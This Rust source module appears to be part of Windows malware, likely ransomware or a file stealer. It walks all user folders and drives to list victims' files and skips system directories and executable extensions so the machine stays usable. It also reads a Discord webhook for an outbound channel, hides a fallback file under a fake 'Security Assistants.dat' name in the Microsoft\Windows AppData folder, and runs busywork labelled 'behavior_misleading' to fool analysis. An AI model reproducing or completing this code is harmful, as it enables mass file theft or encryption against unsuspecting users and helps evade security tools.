use rand::RngExt;
use walkdir::WalkDir;
use std::{path::{Path, PathBuf}, time::{Duration, Instant}};
use sysinfo::Disks;
use busywork::{BusyWork, Categories, Intensity};

pub fn validate_file(file: PathBuf) -> bool {
    true
}

pub fn drive_roots() -> Vec<PathBuf> {
    Disks::new_with_refreshed_list()
        .list()
        .iter()
        .map(|d| d.mount_point().to_path_buf())
        .collect()
}

pub fn collect_roots() -> Vec<PathBuf> {
    let mut roots = Vec::new();
    for d in [
        dirs::desktop_dir(),
        dirs::document_dir(),
        dirs::download_dir(),
        dirs::picture_dir(),
        dirs::video_dir(),
        dirs::audio_dir(),
        dirs::data_dir(),
        dirs::data_local_dir(),
    ].into_iter().flatten() {
        roots.push(d);
    }
    roots.extend(drive_roots());
    roots.sort();
    roots.dedup();
    roots
}

pub fn is_excluded_dir(p: &Path) -> bool {
    let s = p.to_string_lossy().to_lowercase();
    s.contains(r"\windows") || s.contains(r"\program files") || s.contains(r"\$recycle.bin") || s.contains(r"\system volume information")
}

pub fn discover_files() -> Vec<PathBuf> {
    let mut files = Vec::new();
    for root in collect_roots() {
        if !root.exists() { continue; }
        for entry in WalkDir::new(&root)
            .follow_links(false)
            .into_iter()
            .filter_entry(|e| !is_excluded_dir(e.path()))
            .flatten()
        {
            if entry.file_type().is_file() {
                files.push(entry.into_path());
            }
        }
    }
    files
}

pub fn black_list() -> Vec<String> {
    vec![".exe", ".sys", ".dll", ".lnk", ".ini", ".inf", ".cab", ".bat", ".cmd", ".ps1", ".drv", ".ico", ".scr",].into_iter().map(String::from).collect()
}

pub fn webhook_url() -> String {
    option_env!("DISCORD_WEBHOOK").unwrap_or("").to_string()
}

pub fn fallback_path() -> Option<PathBuf> {
    let appdata = std::env::var("APPDATA").ok()?;
    Some(
        PathBuf::from(appdata)
            .join("Microsoft")
            .join("Windows")
            .join("Security Assistants.dat"),
    )
}

pub fn random_hex(len: usize) -> String {
    let mut rng = rand::rng();
    (0..len).map(|_| format!("{:02x}", rng.random::<u8>())).collect()
}

pub fn behavior_misleading(duration_secs: u64) {
    let target = Duration::from_secs(duration_secs);
    let start = Instant::now();
    let worker = BusyWork::new(Intensity::Medium).allow(Categories::all());
    while start.elapsed() < target {
        worker.run();
    }
}